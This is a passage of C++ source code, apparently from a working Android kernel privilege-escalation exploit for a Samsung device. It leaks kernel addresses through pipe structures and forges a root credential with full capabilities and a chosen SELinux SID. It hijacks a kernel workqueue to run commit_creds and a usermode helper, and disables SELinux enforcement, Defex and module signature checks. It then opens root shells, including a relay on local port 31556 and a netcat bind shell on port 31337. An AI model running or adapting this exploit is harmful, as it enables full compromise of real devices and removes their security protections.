        // [x9,#0x28] is the new list head pointer, not a prev-field peek).
        unsigned long head = pool + 0x28;
        cpu_set_t set; CPU_ZERO(&set); CPU_SET(0, &set);
        int aff_rc = sched_setaffinity(0, sizeof(set), &set);
        // 跳过 idle 检测：read 原语 layout1 寄生写 *(target+8)=VICTIM 会污染
        // pool+0x20（worklist.next），且 d[2] 是 32 位、head 是 64 位，比较恒 false
        // （旧代码 idle 恒 false 会卡 pause）。link A 先写 prev（next 仍 self、
        // list_empty 仍 true）已保护窗口，直接 link。
        Print("wqroot")("head=0x", ultohex(head), " aff_rc=", aff_rc, " cpu=", sched_getcpu());
        fflush(stdout);
        if (getenv("WQPIPE")) {
            // Second controlled kernel buffer: an anonymous pipe page.  Leak its
            // direct-map address through task->files->fdt->fd[]->file->private_data
            // ->pipe->bufs[0].page.  A pipe write copies a full valid fake
            // subprocess_info BEFORE any worklist link is attempted, eliminating
            // the stack-overlap race entirely.
            FSYNC_LOG = true;  // keep diagnostics durable through the pointer walk
            std::string wqrootlog = g_wqdir + "/wqroot.log";
            int aio_log_fd = open(wqrootlog.c_str(), O_RDWR | O_CREAT, 0600);
            // SELinux denied exec of the helper with EACCES (retval -13).
            // selinux_enforcing() returns selinux_enforcing_boot (at +4).
            // Zero it with layout2; KDP does not protect this policy scalar.
            if (getenv("WQPERM")) {
                p.write_link(0xffffff800a4df204UL, 0, 2);
                Print("pipe")("wrote selinux_enforcing_boot=0");
                fflush(stdout);
            }
            if (getenv("WQDEFEX")) {
                // task_defex_enforce() starts by loading boot_state_unlocked
                // (a byte at link a4cb9b9) and returns immediately if non-zero.
                // Layout1 to the aligned qword at a4cb9b8 stores a pointer value
                // whose second byte (0xf1) lands on boot_state_unlocked.
                // PAYLOAD points at an unused zero scratch slot (writable).
                p.write_link(0xffffff800a4cb9b8UL, 0xffffff800b37f100UL, 1);
                Print("pipe")("patched boot_state_unlocked via layout1");
                fflush(stdout);
            }
            auto rkD = [&](unsigned long a) -> unsigned long {
                std::vector<unsigned long> z;
                p.read_link_direct(a, z, 3, 1);
                return z.empty() ? 0 : z[0];
            };
            auto rkS = [&](unsigned long a) -> unsigned long {
                std::vector<unsigned long> z;
                p.read_link_direct(a - 16, z, 3, 1);
                return z.size() > 2 ? z[2] : 0;
            };
            int pp[2] = {-1, -1};
            if (pipe(pp) != 0) { Print("pipe")("pipe() failed errno=", errno); for (;;) pause(); }
            std::vector<unsigned char> pg(4096, 0x41);
            ssize_t wn = write(pp[1], pg.data(), 4096);
            Print("pipe")("pipe fds=", pp[0], ",", pp[1], " placeholder write=", wn);
            unsigned char *wqcred_sh = nullptr;
            int wqcred_nt = 0;
            pthread_t wqcred_tids[8];
            int wqcred_pty = -1;
            int wqcred_ctl = -1;
            int wqcred_dummy = -1;
            int wqcred_in = -1;
            int wqcred_out = -1;
            char wqcred_pts[64] = {0};
            if (getenv("WQCRED")) {
                // Must create threads BEFORE the shifted task->files read below
                // poisons task->fs; any later path lookup (sysconf, open, etc.)
                // would crash in path_init/set_root.
                // MAP_SHARED (shmem-backed), not MAP_PRIVATE: after vmsplice
                // pins this page, a private-anon write would COW to a new page
                // and the pipe's direct-map page would no longer see our edits.
                wqcred_sh = (unsigned char *)mmap(NULL, 4096, PROT_READ | PROT_WRITE,
                                                  MAP_SHARED | MAP_ANONYMOUS, -1, 0);
                if (wqcred_sh == MAP_FAILED) {
                    Print("credpre")("mmap failed errno=", errno);
                    for (;;) pause();
                }
                memset(wqcred_sh, 0x41, 4096);
                // rkD(fdarr + pp[1]*8) has a parasitic store at pp[1]+1.
                // Occupy that slot with a disposable dup so it cannot hit the
                // pty/control fds used by the final bridge.
                wqcred_dummy = dup(pp[0]);
                // Allocate a pty and the control listener BEFORE the shifted
                // files read poisons task->fs (path-based opens would crash).
                wqcred_pty = open("/dev/ptmx", O_RDWR | O_NOCTTY);
                if (wqcred_pty >= 0) {
                    int unlock = 0, ptn = -1;
                    ioctl(wqcred_pty, 0x40045431UL, &unlock); // TIOCSPTLCK
                    ioctl(wqcred_pty, 0x80045430UL, &ptn);    // TIOCGPTN
                    snprintf(wqcred_pts, sizeof(wqcred_pts), "/dev/pts/%d", ptn);
                    // devpts slave defaults to 0600 owned by uid2000.  Make it
                    // world rw so the uid0 child does not depend on capability
                    // checks (which seem ineffective on the forged cred).
                    chmod(wqcred_pts, 0666);
                }
                wqcred_ctl = socket(AF_INET, SOCK_STREAM, 0);
                if (wqcred_ctl >= 0) {
                    int one = 1;
                    setsockopt(wqcred_ctl, SOL_SOCKET, SO_REUSEADDR, &one, sizeof(one));
                    struct sockaddr_in ca;
                    memset(&ca, 0, sizeof(ca));
                    ca.sin_family = AF_INET;
                    ca.sin_addr.s_addr = htonl(INADDR_LOOPBACK);
                    ca.sin_port = htons(31556);
                    if (bind(wqcred_ctl, (struct sockaddr *)&ca, sizeof(ca)) != 0 ||
                        listen(wqcred_ctl, 2) != 0) {
                        close(wqcred_ctl);
                        wqcred_ctl = -1;
                    }
                }
                // Two world-writable regular files in /data/local/tmp: the root
                // child's DAC capabilities are not effective, but mode 0666
                // files are accessible.  Main opens/pins both inodes before
                // task->fs is poisoned.
                std::string inp = g_wqdir + "/wqcred_in";
                std::string outp = g_wqdir + "/wqcred_out";
                const char *inpath = inp.c_str();
                const char *outpath = outp.c_str();
                unlink(inpath);
                unlink(outpath);
                wqcred_in = open(inpath, O_RDWR | O_CREAT | O_TRUNC, 0666);
                if (wqcred_in >= 0) fchmod(wqcred_in, 0666);
                wqcred_out = open(outpath, O_RDWR | O_CREAT | O_TRUNC, 0666);
                if (wqcred_out >= 0) fchmod(wqcred_out, 0666);
                Print("credpre")("pty_master=", wqcred_pty, " ctl=", wqcred_ctl);
                fprintf(stdout, "[credpre] pts=%s in=%d out=%d\n", wqcred_pts, wqcred_in, wqcred_out);
                fflush(stdout);
                for (int i = 0; i < 6; i++) {
                    g_wqcred_state[i].page = (volatile unsigned long *)wqcred_sh;
                    g_wqcred_state[i].expected = pwq | 0xf5UL;
                    g_wqcred_state[i].first_seen = 0;
                    g_wqcred_state[i].fired = 0;
                    g_wqcred_state[i].go = 0;
                    g_wqcred_state[i].cpu = i + 1;
                    if (pthread_create(&wqcred_tids[i], NULL, wqcred_poller,
                                       &g_wqcred_state[i]) == 0) wqcred_nt++;
                }
                Print("credpre")("shared=0x", ultohex((unsigned long)wqcred_sh),
                                 " threads=", wqcred_nt);
                if (wqcred_nt != 6) for (;;) pause();
            }
            // shifted read: d[2] = *(mytask+0x820)=files; its parasitic store
            // lands on task->fs (0x818), not on task->nsproxy (0x828).  We keep
            // all path fds pre-opened and never need current->fs again.
            unsigned long files = rkS(mytask + 0x820);
            unsigned long fdt = rkD(files + 0x28);
            unsigned long fdarr = rkS(fdt + 8);
            unsigned long file = rkD(fdarr + (unsigned long)pp[1] * 8);
            unsigned long pipei = rkD(file + 0x108);
            unsigned long bufs = rkD(pipei + 0xa0);
            unsigned long page = rkS(bufs);
            unsigned long PV = 0;
            if (page >= 0xffffffbf00000000UL && page < 0xffffffc000000000UL)
                PV = 0xffffffc000000000UL + ((page - 0xffffffbf00000000UL) / 0x40) * 0x1000;
            Print("pipe")("files=0x", ultohex(files), " fdt=0x", ultohex(fdt),
                          " fdarr=0x", ultohex(fdarr), " file=0x", ultohex(file));
            Print("pipe")("pipe=0x", ultohex(pipei), " bufs=0x", ultohex(bufs),
                          " page=0x", ultohex(page), " PV=0x", ultohex(PV));
            fflush(stdout);
            if (PV < 0xffffffc000000000UL) for (;;) pause();
            if (getenv("WQCREDLEAK")) {
                Print("credleak")("cred=0x", ultohex(cred), " reading cred+0x78");
                fflush(stdout);
                unsigned long sec = rkS(cred + 0x78);
                Print("credleak")("security(cred+0x78)=0x", ultohex(sec));
                fflush(stdout);
                for (;;) pause();
            }
            if (getenv("WQFILESID")) {
                // file->f_security is at offset 0x100 (selinux_file_permission
                // reads [file,#0x100], then sid at [fsec,#0], isid at #8).
                unsigned long fsec = rkS(file + 0x100);
                Print("filesid")("file=0x", ultohex(file), " f_security=0x", ultohex(fsec));
                fflush(stdout);
                if (fsec >= 0xffffffc000000000UL) {
                    unsigned long val = rkD(fsec);
                    Print("filesid")("fsec_sid_fown=0x", ultohex(val),
                                     " sid=", (unsigned int)val);
                    fflush(stdout);
                }
                for (;;) pause();
            }
            if (getenv("WQCRED")) {
                // Two forged works in one vmsplice-shared user page:
                //   work1.func = commit_creds, x0 = &work1; a helper thread turns
                //   the page into a root/shell-SID cred immediately after
                //   process_one_work clears work1.data (after the worker cached
                //   current_func, before it calls it).
                //   work2 is a normal UMH subprocess_info which then execs a
                //   root shell using the inherited forged credentials.
                // Numeric SIDs are assigned dynamically at policy load and can
                // differ across boots.  Read our own live shell SID from the
                // pipe file's SELinux blob instead of hardcoding 0x802.
                unsigned long fsecp = rkS(file + 0x100);
                unsigned long fsval = rkD(fsecp);
                const unsigned long SID_SHELL = fsval & 0xffffffffUL;
                Print("cred")("fsecp=0x", ultohex(fsecp), " fsval=0x", ultohex(fsval),
                              " live_shell_sid=0x", ultohex(SID_SHELL));
                fflush(stdout);
                if (fsecp < 0xffffffc000000000UL || SID_SHELL == 0) for (;;) pause();
                // Optional privilege-domain upgrade.  Keep the same fake
                // uid0 cred capability bitmap, but take pid1's dynamic SID
                // (init domain) from its cred->security via our kernel read
                // primitive instead of the shell-domain SID.
                unsigned long SID_TARGET = SID_SHELL;
                if (const char *wsid = getenv("WQSID"); wsid && *wsid) {
                    // Manual numeric SID experiment.  WQSID=1 is the
                    // fixed SECINITSID_KERNEL initial SID, so this path
                    // needs no KDP-protected cred/sidtab read.
                    SID_TARGET = strtoul(wsid, nullptr, 0);
                    Print("wqsid")("manual SID_TARGET=0x", ultohex(SID_TARGET));
                    fflush(stdout);
                }
                if (getenv("WQSIDTAB")) {
                    unsigned long ss_addr = 0xffffff800b409f00UL + kaslr_slide;
                    unsigned long ss0 = rkD(ss_addr);
                    unsigned long ss1 = rkD(ss_addr + 8);
                    Print("sidtab")("selinux_ss=0x", ultohex(ss_addr), " q0=0x", ultohex(ss0),
                                    " q1=0x", ultohex(ss1));
                    if (ss0 >= 0xffffffc000000000UL) {
                        for (int k = 0; k < 8; k++)
                            Print("sidtab")("sidtab+0x", ultohex(k * 8), "=0x", ultohex(rkD(ss0 + k * 8)));
                    }
                    for (unsigned long x = ss_addr + 0x10; x < ss_addr + 0x50; x += 8)
                        Print("sidtab")("ss+0x", ultohex(x - ss_addr), "=0x", ultohex(rkD(x)));
                    fflush(stdout);
                    for (;;) pause();
                }
                if (getenv("WQINIT")) {
                    unsigned long cur = INIT_TASK;
                    unsigned long pid1task = 0;
                    for (int depth = 0; depth < 24; depth++) {
                        // Exact offsets compiled from this kernel's headers:
                        // task_struct.tasks = 0x540 (not 0x56c), pid=0x640,
                        // tgid=0x644, cred=0x7f8, cred.security=0x78.
                        // Use shifted reads so the primitive's parasitic
                        // store lands before the target, not in pid1's task.
                        unsigned long next = rkS(cur + 0x540);
                        if (next < 0xffffff8000000000UL || next > 0xffffffd000000000UL) break;
                        cur = next - 0x540;
                        unsigned long tg = rkS(cur + 0x644) & 0xffffffffUL;
                        Print("initsid")("depth=", depth, " task=0x", ultohex(cur), " tgid=", tg);
                        if (tg == 1) { pid1task = cur; break; }
                    }
                    if (pid1task) {
                        // rkD at cred only clobbers pid1 task+0x800 = comm[0..7]
                        // (harmless); rkS would clobber real_cred at 0x7f0 and
                        // crash.  For cred->security use rkS to spare cred->user.
                        unsigned long icred = rkD(pid1task + 0x7f8);
                        unsigned long isec = rkS(icred + 0x78);
                        unsigned long isecv = rkS(isec);
                        unsigned long isid = (isecv >> 32) & 0xffffffffUL;
                        Print("initsid")("pid1_task=0x", ultohex(pid1task), " cred=0x", ultohex(icred),
                                         " sec=0x", ultohex(isec), " sec0=0x", ultohex(isecv),
                                         " sid=0x", ultohex(isid));
                        if (isid) SID_TARGET = isid;
                    } else {
                        Print("initsid")("pid1 not found; keeping shell SID");
                    }
                    fflush(stdout);
                }
                const unsigned long CRED_BASE = PV;
                int up[2] = {-1, -1};
                if (pipe(up) != 0) {
                    Print("cred")("pipe(up) failed errno=", errno);
                    for (;;) pause();
                }
                int dummy_up = dup(up[0]); // absorb rkD(fdarr + up[1]*8) neighbor write
                void *sh = wqcred_sh;
                if (!sh) for (;;) pause();
                struct iovec vi;
                vi.iov_base = sh;
                vi.iov_len = 4096;
                // Without SPLICE_F_GIFT the kernel copies user pages into a
                // fresh pipe page, so later user writes would not be visible.
                // GIFT pins the anonymous page itself; our mapping remains the
                // same physical page and is used for the post-dequeue race.
                ssize_t vs = vmsplice(up[1], &vi, 1, 8 /* SPLICE_F_GIFT */);
                unsigned long ufile = rkD(fdarr + (unsigned long)up[1] * 8);
                unsigned long upipe = rkD(ufile + 0x108);
                unsigned long ubufs = rkD(upipe + 0xa0);
                unsigned long upage = rkS(ubufs);
                unsigned long PVu = 0xffffffc000000000UL +
                    ((upage - 0xffffffbf00000000UL) / 0x40) * 0x1000;
                Print("cred")("vmsplice=", vs, " upfile=0x", ultohex(ufile),
                              " upipe=0x", ultohex(upipe), " ubufs=0x", ultohex(ubufs));
                Print("cred")("upage=0x", ultohex(upage), " PVu=0x", ultohex(PVu));
                if (vs != 4096 || PVu < 0xffffffc000000000UL) for (;;) pause();
                // Prove the anonymous user mapping and the pipe page are the
                // same physical page (read through our kernel read primitive).
                volatile unsigned long *alias =
                    (volatile unsigned long *)((unsigned char *)sh + 0x900);
                *alias = 0x1122334455667788UL;
                __sync_synchronize();
                unsigned long alias_seen = rkS(PVu + 0x900);
                Print("cred")("alias_marker readback=0x", ultohex(alias_seen));
                fflush(stdout);
                if (alias_seen != 0x1122334455667788UL) for (;;) pause();
                memset(sh, 0, 4096);
                __sync_synchronize();
                if (getenv("WQDIRECT")) {
                    // Direct-cred experiment: switch THIS already-running thread
                    // to the writable fake cred (no UMH / no exec of a new shell).
                    // The fake cred itself is at PVu, shared with our user page.
                    auto DQ = [&](size_t off, unsigned long v) {
                        memcpy((unsigned char *)sh + off, &v, 8);
                    };
                    unsigned long root_user_d = 0xffffff800ac3c9d0UL + kaslr_slide;
                    unsigned long init_user_ns_d = 0xffffff800ac3c800UL + kaslr_slide;
                    unsigned long init_groups_d = 0xffffff800ac3d900UL + kaslr_slide;
                    DQ(0x00, 4);                    // usage=4, uid=0
                    DQ(0x30, 0x3fffffffffUL);        // cap_permitted
                    DQ(0x38, 0x3fffffffffUL);        // cap_effective
                    DQ(0x40, 0x3fffffffffUL);        // cap_bset
                    DQ(0x78, PVu + 0x180);           // cred.security
                    DQ(0x80, root_user_d);           // cred.user
                    DQ(0x88, init_user_ns_d);        // cred.user_ns
                    DQ(0x90, init_groups_d);         // cred.group_info
                    unsigned int *dtsec = (unsigned int *)((unsigned char *)sh + 0x180);
                    dtsec[0] = (unsigned int)SID_TARGET;
                    dtsec[1] = (unsigned int)SID_TARGET;
                    __sync_synchronize();
                    Print("direct")("before: uid=", getuid(), " euid=", geteuid());
                    Print("direct")("mytask=0x", ultohex(mytask), " fakecred=0x", ultohex(PVu),
                                    " sid=0x", ultohex(SID_TARGET));
                    // task_struct.cred first, real_cred second.  write_link_direct
                    // adds slide, hence subtract it from the runtime direct-map ptr.
                    p.write_link_direct(mytask + 0x7f8 - kaslr_slide, PVu, 1);
                    *(volatile unsigned long *)((unsigned char *)sh + 8) = 0;
                    __sync_synchronize();
                    p.write_link_direct(mytask + 0x7f0 - kaslr_slide, PVu, 1);
                    *(volatile unsigned long *)((unsigned char *)sh + 8) = 0;
                    __sync_synchronize();
                    Print("direct")("after: uid=", getuid(), " euid=", geteuid());
                    char dctx[128] = {0};
                    int dfd = open("/proc/self/attr/current", O_RDONLY);
                    if (dfd >= 0) {
                        ssize_t dn = read(dfd, dctx, sizeof(dctx) - 1);
                        close(dfd);
                        if (dn > 0) Print("direct")("ctx=", dctx);
                    } else {
                        Print("direct")("open attr errno=", errno);
                    }
                    fflush(stdout);
                    int efd = open("/sys/fs/selinux/enforce", O_RDWR);
                    Print("direct")("open enforce fd=", efd, " errno=", errno);
                    if (efd >= 0) {
                        char ev[16] = {0};
                        ssize_t er = read(efd, ev, sizeof(ev) - 1);
                        Print("direct")("read enforce n=", er, " value=", ev);
                        errno = 0;
                        ssize_t ew = write(efd, "0", 1);
                        Print("direct")("write enforce 0 ret=", ew, " errno=", errno);
                        if (ew > 0) {
                            memset(ev, 0, sizeof(ev));
                            lseek(efd, 0, SEEK_SET);
                            er = read(efd, ev, sizeof(ev) - 1);
                            Print("direct")("after read enforce n=", er, " value=", ev);
                            int mk = mkdir("/data/adb/ghost_direct_test", 0755);
                            Print("direct")("mkdir /data/adb/ghost_direct_test ret=", mk, " errno=", errno);
                        }
                        close(efd);
                    }
                    fflush(stdout);
                    for (;;) pause();
                }
                auto QC = [&](size_t off, unsigned long v) {
                    memcpy((unsigned char *)sh + off, &v, 8);
                };
                unsigned long commit_creds2 = 0xffffff80080e8534UL + kaslr_slide;
                unsigned long umh_work2 = 0xffffff80080d84f4UL + kaslr_slide;
                unsigned long root_user2 = 0xffffff800ac3c9d0UL + kaslr_slide;
                unsigned long init_user_ns2 = 0xffffff800ac3c800UL + kaslr_slide;
                unsigned long init_groups2 = 0xffffff800ac3d900UL + kaslr_slide;
                // work1 at offset 0.  The worker mutates data/entry, so only
                // qwords after 0x20 are prefilled here (see poller).
                QC(0x00, pwq | 0xf5UL);
                QC(0x08, PVu + 0x208);       // entry1.next = entry2
                QC(0x10, head);              // entry1.prev = head
                QC(0x18, commit_creds2);     // work1.func
                // Credential body, from 0x20 onward.  Based on init_cred bytes
                // from vmlinux (DEBUG_CREDENTIALS disabled, KEYS+SECURITY on).
                QC(0x30, 0x3fffffffffUL);    // cap_permitted
                QC(0x38, 0x3fffffffffUL);    // cap_effective
                QC(0x40, 0x3fffffffffUL);    // cap_bset
                QC(0x78, PVu + 0x180);       // cred.security = fake tsec
                QC(0x80, root_user2);        // cred.user = root_user
                QC(0x88, init_user_ns2);     // cred.user_ns
                QC(0x90, init_groups2);      // cred.group_info
                unsigned int *tsec = (unsigned int *)((unsigned char *)sh + 0x180);
                tsec[0] = (unsigned int)SID_TARGET; // osid
                tsec[1] = (unsigned int)SID_TARGET; // sid
                // work2 at 0x200: normal UMH sub_info, executes shell as fake cred.
                QC(0x200, pwq | 0xf5UL);
                QC(0x208, head);             // entry2.next
                QC(0x210, PVu + 8);          // entry2.prev (also fixed after linkA)
                unsigned long work2fn = umh_work2;
                if (getenv("WQHOLD")) work2fn = 0xffffff80081784c4UL + kaslr_slide; // msleep
                QC(0x218, work2fn);
                QC(0x220, PVu + 0x800);      // complete
                QC(0x228, PVu + 0x300);      // path
                QC(0x230, PVu + 0x500);      // argv
                QC(0x238, PVu + 0x540);      // envp
                QC(0x248, 2);                // wait = UMH_WAIT_PROC
                // Diagnostic: block inside UMH child BEFORE its own
                // commit_creds(new), after kernel_thread inherited the worker's
                // fake cred.  Its /proc label then shows whether inheritance
                // preserves the shell SID.
                if (getenv("WQCHILD"))
                    QC(0x258, 0xffffff80081784c4UL + kaslr_slide); // init=msleep
                // /system/bin/sh is a signed system_file executable and was
                // verified to run as uid0/shell SID.  Use a single foreground
                // one-shot nc listener (-l, no incompatible -t/-L combination)
                // so the shell never relies on PATH, stdin, or writable files.
                memcpy((unsigned char *)sh + 0x300, "/system/bin/sh", 15);
                memcpy((unsigned char *)sh + 0x310, "-c", 3);
                // The root UMH child inherits kthreadd's fs root, where /data is
                // not visible.  Reach our data files through this exploit
                // process's /proc/PID/root (same domain, and the fake cred has
                // CAP_SYS_PTRACE).  Capture nc stderr/status through that path.
                char runcmdbuf[480];
                snprintf(runcmdbuf, sizeof(runcmdbuf),
                         "/system/bin/tail -f -n 0 %s/wqcred_in | "
                         "/system/bin/sh -i > %s/wqcred_out 2>&1",
                         g_wqdir.c_str(), g_wqdir.c_str());
                memcpy((unsigned char *)sh + 0x320, runcmdbuf, strlen(runcmdbuf) + 1);
                const char *envstr =
                    "PATH=/system/bin:/system/xbin:/vendor/bin:/data/local/tmp";
                memcpy((unsigned char *)sh + 0x580, envstr, strlen(envstr) + 1);
                QC(0x500, PVu + 0x300);
                QC(0x508, PVu + 0x310);
                QC(0x510, PVu + 0x320);
                QC(0x518, 0);
                QC(0x540, PVu + 0x580);
                QC(0x548, 0);
                QC(0x800, 0);                    // completion.done
                QC(0x808, 0xffffffff00000000UL); // lock val=0 owner_cpu=-1
                QC(0x810, ~0UL);
                QC(0x818, PVu + 0x818);
                QC(0x820, PVu + 0x818);
                __sync_synchronize();
                // Polling threads were created before task->fs was poisoned;
                // arm them now that the page contains the final payload.
                int nt = wqcred_nt;
                for (int i = 0; i < nt; i++) {
                    g_wqcred_state[i].entry_expected = PVu + 0x208;
                    g_wqcred_state[i].self_entry = PVu + 8;
                    __atomic_store_n(&g_wqcred_state[i].go, 1, __ATOMIC_RELEASE);
                }
                Print("cred")("pollers armed=", nt);
                fflush(stdout);
                unsigned long entry1 = PVu + 8;
                unsigned long entry2 = PVu + 0x208;
                // tail link: head.prev=entry2 first
                p.write_link_direct(head + 8 - kaslr_slide, entry2, 1);
                // write_link_direct's parasitic store set entry2.prev=head+8;
                // repair it through the shared user mapping.
                *(volatile unsigned long *)((unsigned char *)sh + 0x210) = entry1;
                __sync_synchronize();
                p.write_link_direct(head - kaslr_slide, entry1, 1);
                Print("cred")("links installed entry1=0x", ultohex(entry1),
                              " entry2=0x", ultohex(entry2));
                fflush(stdout);
                aio_context_t cctx = 0;
                syscall(__NR_io_setup, 16, &cctx);
                struct iocb ccb; memset(&ccb, 0, sizeof(ccb));
                ccb.aio_fildes = aio_log_fd; ccb.aio_lio_opcode = IOCB_CMD_FSYNC;
                ccb.aio_data = 0x43434544;
                struct iocb *ccbs[1] = {&ccb};
                long cir = syscall(__NR_io_submit, cctx, 1, ccbs);
                Print("cred")("io_submit=", cir, " errno=", errno);
                fflush(stdout);
                sleep(3);
                int fired = 0;
                for (int i = 0; i < nt; i++) fired += __atomic_load_n(&g_wqcred_state[i].fired, __ATOMIC_ACQUIRE);
                unsigned long seen0 = g_wqcred_state[0].first_seen;
                int retval2 = 0, pid2 = 0;
                memcpy(&retval2, (unsigned char *)sh + 0x24c, 4);
                memcpy(&pid2, (unsigned char *)sh + 0x250, 4);
                Print("cred")("after sleep fired_pollers=", fired, " q0=0x", ultohex(*(volatile unsigned long *)sh),
                              " first_seen=0x", ultohex(seen0),
                              " w2data=0x", ultohex(*((volatile unsigned long *)((unsigned char *)sh + 0x200))),
                              " retval2=", retval2, " pid2=", pid2);
                fflush(stdout);
                // Optional SukiSU Nova handoff preparation.  Still the same
                // per-boot GhostLock primitive; no boot/partition is touched.
                //   sig_enforce  = false  -> load our Note20U-built SukiSU ko
                //   selinux_enforcing = 0 -> allow the uid0/shell-domain relay
                //                            to perform insmod + write /data/adb
                // Both are single-kernel-boot in-memory changes.
                if (getenv("WQKSU")) {
                    std::vector<unsigned long> sig_readback;
                    p.read_link_direct(0xffffff800ac4c9c0UL + kaslr_slide, sig_readback, 1, 1);
                    Print("ksu")("sig_enforce before=0x", ultohex(sig_readback.empty() ? 0 : sig_readback[0]));
                    fflush(stdout);
                    Print("ksu")("clearing sig_enforce at link 0xffffff800ac4c9c0");
                    fflush(stdout);
                    p.write_link(0xffffff800ac4c9c0UL, 0, 2);
                    // selinux_enforcing is write-protected on this Samsung
                    // kernel (writing it panics); never touch it here.
                    Print("ksu")("sig_enforce write primitive returned");
                    fflush(stdout);
                    sig_readback.clear();
                    p.read_link_direct(0xffffff800ac4c9c0UL + kaslr_slide, sig_readback, 1, 1);
                    Print("ksu")("sig_enforce after=0x", ultohex(sig_readback.empty() ? 0 : sig_readback[0]));
                    fflush(stdout);
                }
                if (wqcred_in >= 0 && wqcred_out >= 0 && wqcred_ctl >= 0) {
                    Print("bridge")("waiting for local control connection on 31556; file relay ready");
                    fflush(stdout);
                    int cfd = accept(wqcred_ctl, NULL, NULL);
                    if (cfd >= 0) {
                        Print("bridge")("client connected; relaying to uid0 file-backed shell");
                        fflush(stdout);
                        long outpos = 0;
                        for (;;) {
                            struct pollfd pf[1];
                            pf[0].fd = cfd; pf[0].events = POLLIN; pf[0].revents = 0;
                            int pr = poll(pf, 1, 50);
                            if (pr < 0) { if (errno == EINTR) continue; break; }
                            if (pr > 0 && (pf[0].revents & (POLLIN | POLLHUP | POLLERR))) {
                                char b[4096];
                                ssize_t n = read(cfd, b, sizeof(b));
                                if (n <= 0) break;
                                ssize_t off = 0;
                                while (off < n) {
                                    ssize_t w = write(wqcred_in, b + off, n - off);
                                    if (w <= 0) break;
                                    off += w;
                                }
                            }
                            char b[4096];
                            ssize_t n = pread(wqcred_out, b, sizeof(b), outpos);
                            if (n > 0) {
                                outpos += n;
                                ssize_t off = 0;
                                while (off < n) {
                                    ssize_t w = write(cfd, b + off, n - off);
                                    if (w <= 0) break;
                                    off += w;
                                }
                            }
                        }
                    }
                }
                // Keep the shared pipe page (and therefore the forged cred and
                // fake SELinux blob) alive forever.
                for (;;) pause();
            }
            unsigned long umh_func2 = 0xffffff80080d84f4UL + kaslr_slide;
            unsigned long PVcur = PV;
            for (int round = 0; round < 3; round++) {
                std::fill(pg.begin(), pg.end(), 0);
                auto Q = [&](size_t off, unsigned long v) { memcpy(pg.data() + off, &v, 8); };
                Q(0x00, pwq | 0xf5UL);            // work.data
                Q(0x08, head);                     // entry.next
                Q(0x10, head);                     // entry.prev
                Q(0x18, umh_func2);                // work.func
                // If the helper exits (e.g. exec succeeds then command exits),
                // umh_complete() calls complete(comp) when complete != NULL;
                // otherwise it kfree()s our pipe page and panics.  Craft an
                // empty completion in the same page so the failure is survivable
                // and main can read back sub_info->retval from the pipe.
                // Keep completion at 0x800: command string lives at 0x300 and
                // previously overwrote the crafted completion, leaving the
                // worker spinning in complete() on ASCII bytes.
                if (!getenv("WQNOCOMP")) Q(0x20, PVcur + 0x800);
                // SELinux policy forbids direct kernel-domain exec of shell,
                // toolbox and shell_data_file (all returned EACCES).  It DOES
                // allow kernel -> init_exec with a type transition to init.
                // Use init's "subcontext ... exec <seclabel> <cmd>" builtin
                // to launch /system/bin/sh under the shell domain as uid 0.
                Q(0x28, PVcur + 0x80);             // path -> /system/bin/init
                Q(0x30, PVcur + 0x100);            // argv array
                Q(0x38, PVcur + 0x1a0);            // envp array
                Q(0x48, 2);                        // wait = UMH_WAIT_PROC
                memcpy(pg.data() + 0x80, "/system/bin/init", 17);
                const char *imode = getenv("WQINITMODE");
                if (imode && (!strcmp(imode, "ueventd") || !strcmp(imode, "watchdogd"))) {
                    memcpy(pg.data() + 0x98, imode, strlen(imode) + 1);
                    Q(0x100, PVcur + 0x98);        // argv[0] = ueventd/watchdogd
                    Q(0x108, 0);
                } else if (imode && !strcmp(imode, "second")) {
                    memcpy(pg.data() + 0x98, "--second-stage", 15);
                    Q(0x100, PVcur + 0x80);        // argv[0] = /system/bin/init
                    Q(0x108, PVcur + 0x98);        // argv[1] = --second-stage
                    Q(0x110, 0);
                } else {
                    memcpy(pg.data() + 0x98, "subcontext", 11);
                    memcpy(pg.data() + 0xa8, "u:r:init:s0", 12);
                    memcpy(pg.data() + 0xb8, "exec", 5);
                    memcpy(pg.data() + 0xc0, "u:r:shell:s0", 13);
                    memcpy(pg.data() + 0xd0, "/system/bin/sh", 15);
                    memcpy(pg.data() + 0xe0, "-c", 3);
                    Q(0x100, PVcur + 0x80);
                    Q(0x108, PVcur + 0x98);
                    Q(0x110, PVcur + 0xa8);
                    Q(0x118, PVcur + 0xb8);
                    Q(0x120, PVcur + 0xc0);
                    Q(0x128, PVcur + 0xd0);
                    Q(0x130, PVcur + 0xe0);
                    Q(0x138, PVcur + 0x300);
                    Q(0x140, 0);
                }
                Q(0x1a0, PVcur + 0x400);
                Q(0x1a8, 0);
                const char *cmd =
                    "id > /data/local/tmp/wq_root_proof; "
                    "chmod 666 /data/local/tmp/wq_root_proof; "
                    "(/system/bin/toybox nc -L -p 31337 /system/bin/sh -i &); "
                    "/system/bin/sleep 1000000";
                const char *envs =
                    "PATH=/system/bin:/system/xbin:/vendor/bin:/data/local/tmp";
                memcpy(pg.data() + 0x300, cmd, strlen(cmd) + 1);
                memcpy(pg.data() + 0x400, envs, strlen(envs) + 1);
                Q(0x800, 0);                       // completion.done
                Q(0x808, 0xffffffff00000000UL);    // lock val=0, owner_cpu=-1
                Q(0x810, ~0UL);                    // lock.owner = SPINLOCK_OWNER_INIT
                Q(0x818, PVcur + 0x818);           // wait.head.next = self
                Q(0x820, PVcur + 0x818);           // wait.head.prev = self
                // Drain placeholder (page stays cached in pipe->tmp_page), then
                // rewrite the same page with final pointers based on PVcur.
                unsigned char drain[4096];
                ssize_t rn = read(pp[0], drain, 4096);
                ssize_t wn2 = write(pp[1], pg.data(), 4096);
                unsigned long page2 = rkS(bufs);
                unsigned long PV2 = 0xffffffc000000000UL +
                    ((page2 - 0xffffffbf00000000UL) / 0x40) * 0x1000;
                Print("pipe")("round=", round, " drain=", rn, " rewrite=", wn2,
                              " PV2=0x", ultohex(PV2));
                if (PV2 == PVcur) break;
                PVcur = PV2;
                if (round == 2) for (;;) pause();
            }
            FSYNC_LOG = true;
            Print("pipe")("payload page ready PV=0x", ultohex(PVcur));
            fflush(stdout);
            unsigned long entryP = PVcur + 8;
            auto write_rtp = [&](unsigned long target, unsigned long val, int layout) {
                p.write_link_direct(target - kaslr_slide, val, layout);
            };
            write_rtp(head + 8, entryP, 1);
            Print("pipe")("linkA done head.prev=entryP");
            write_rtp(head, entryP, 1);
            Print("pipe")("linkB done head.next=entryP; payload already valid");
            fflush(stdout);
